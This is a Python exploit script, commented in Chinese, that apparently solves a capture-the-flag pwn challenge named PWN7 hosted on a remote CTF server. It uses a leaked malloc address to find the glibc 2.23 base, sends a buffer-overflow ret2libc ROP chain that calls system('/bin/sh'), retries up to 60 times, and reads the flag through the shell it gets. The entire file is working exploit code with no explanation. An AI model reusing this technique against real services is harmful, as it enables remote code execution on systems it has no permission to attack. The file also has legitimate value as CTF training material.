#!/usr/bin/env python3
# PWN7 远程打靶 —— 宿主机直连（标准库），malloc 泄漏 + ret2libc (glibc 2.23)
import socket, ssl, time, struct, sys

host = "nbnlgm4wdd6gwbyagtsjdmulci.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

POP_RDI = 0x400e23
OFFSET = 0x118
MALLOC_OFF = 0x84180
SYSTEM_OFF = 0x453a0
BINSH_OFF = 0x18ce57
RET_OFF = 0x1f8ec    # clean ret gadget in glibc 2.23 .text (verified 0xc3)
WHITESPACE = b' \t\n\x0b\x0c\r'

def p64(x): return struct.pack("<Q", x)

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)

def recvuntil(s, marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

def attempt():
    s = connect()
    recvuntil(s, b'your gift : ')
    leak_line = b""
    while not leak_line.endswith(b'\n'):
        leak_line += s.recv(1)
    leak = int(leak_line.strip(), 16)
    base = leak - MALLOC_OFF
    system = base + SYSTEM_OFF
    binsh = base + BINSH_OFF
    ret = base + RET_OFF
    payload = b'A' * OFFSET + p64(POP_RDI) + p64(binsh) + p64(ret) + p64(system)
    if any(c in WHITESPACE for c in payload[OFFSET:]):
        s.close()
        return None
    s.sendall(payload + b'\n')
    return s

for i in range(60):
    s = attempt()
    if s is None:
        continue
    time.sleep(0.5)
    s.sendall(b"cat /flag* 2>&1; echo DONE\n")
    time.sleep(1)
    out = b""
    s.settimeout(2)
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            out += d
    except Exception:
        pass
    sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
    s.close()
    break
